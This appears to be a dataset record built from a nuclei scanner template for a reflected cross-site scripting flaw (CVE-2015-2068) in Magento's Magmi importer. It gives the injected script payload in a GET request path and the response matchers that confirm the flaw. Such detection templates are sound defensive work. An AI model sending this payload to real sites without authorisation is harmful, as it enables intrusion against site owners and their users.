# Slot: df9ed4fdd1a499b6
## Domain
security/nuclei/medium

## Invariant
Magento Server Mass Importer - Cross-Site Scripting

## Context
tags: cve2015, cve, plugin, edb, packetstorm, magento, magmi, xss, magmi_project, magento_server, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2015/CVE-2015-2068.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/magmi/web/magmi.php?configstep=2&profile=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['</script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
2uH+7hX4AwvtCArzDA8MB/UJA/sF+QDq8hMB5PPNDu33+BIO/P0FCA7+AhHx6woDC/Mc/wkQ8w4UA/8YB//DIgUX9Pbx/vYE+x8UD/sCCfjy+Qf4CRIKJh8A7esf9+gJBgH5f/8E/P4H/fD2GAP3/hDeBfL5+gYg//0QAwkQ/xL8EvcD9RMICQEHGArrB/Xr+xYBFevvBBv0AesOCwn56wz0CDD6x/Ea6/XvBAHrAPT7EQQOCAPvGADu/QQB+/ID/BAJA/QHDuQbD/wC6wz6+vgK9RQIBO/99CseCfUR9Ir7Af/s5woFBQcpDf7k6f8O3fT+BPXrAhkQKP3/8wYUEeMF/RMIChDr+vnnCfYA/AUA/Az6BQf+9Av7CQX0+fUO8hDzGP70KPUECAvd/vMWDRv/C/8M5vEG/PPq3QQL/6EKCwX78/rn9QwPBP8L+ggTAQPp+PhCFuv67wMDAuMJDAgPEv8DBgPg+O/68+f8/QD9/gHw8BAUA/D0FBfwEw7n

## Metadata
- source: marked
- severity: medium
